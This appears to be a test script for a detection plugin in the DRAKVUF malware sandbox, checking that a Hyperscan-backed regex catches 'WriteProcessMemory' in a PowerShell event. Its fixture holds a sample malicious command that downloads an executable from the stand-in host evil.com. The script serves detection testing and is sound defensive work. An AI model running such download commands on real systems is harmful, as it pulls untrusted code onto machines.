#!/usr/bin/env python3
"""Test with fresh Hyperscan instance after fix."""

import sys
sys.path.insert(0, '/opt/drakvuf-sandbox/detection-plugin')

# Mock the context to avoid __post_init__ issues
from unittest.mock import Mock
from drakrun.analyzer.postprocessing.plugins.detection import context
context.process_tree = Mock()

# Force reimport to get fresh instance
import importlib
import drakrun.analyzer.postprocessing.plugins.detection.expr as expr_module
importlib.reload(expr_module)

from drakrun.analyzer.postprocessing.plugins.detection.models import PowerShellScriptEvent
from drakrun.analyzer.postprocessing.plugins.detection.expr import f, _multi_pattern_matcher

# Create a test event
test_event = PowerShellScriptEvent(
    evtid=1,
    timestamp="test",
    pid=1234,
    process_name="test.exe",
    script_content="Invoke-WebRequest -Uri 'http://evil.com/WriteProcessMemory.exe' -OutFile 'evil.exe'",
)

print("Test with fresh Hyperscan instance:")
print(f"  script_content: {test_event.script_content}")
print()

# Create condition first (this adds the pattern)
regex_condition = f.script_content.ire("WriteProcessMemory")
print(f"  Condition created: {regex_condition}")
print(f"  _pattern_id: {regex_condition._pattern_id}")
print(f"  Patterns in matcher: {list(_multi_pattern_matcher._patterns.keys())}")
print()

# Build Hyperscan database
print("Building Hyperscan database...")
_multi_pattern_matcher._build_hyperscan()
print(f"  Database built: {_multi_pattern_matcher._db_built}")
print(f"  Database: {_multi_pattern_matcher._hs_db}")
print()

# Test matcher directly
print("Testing multi-pattern matcher directly:")
matches = _multi_pattern_matcher.match(test_event.script_content)
print(f"  Matches: {matches}")
print()

# Test regex condition
result = regex_condition.evaluate(test_event)
print(f"  Result: {result}")
print(f"  Expected: True")
print(f"  {'PASS' if result else 'FAIL'}")
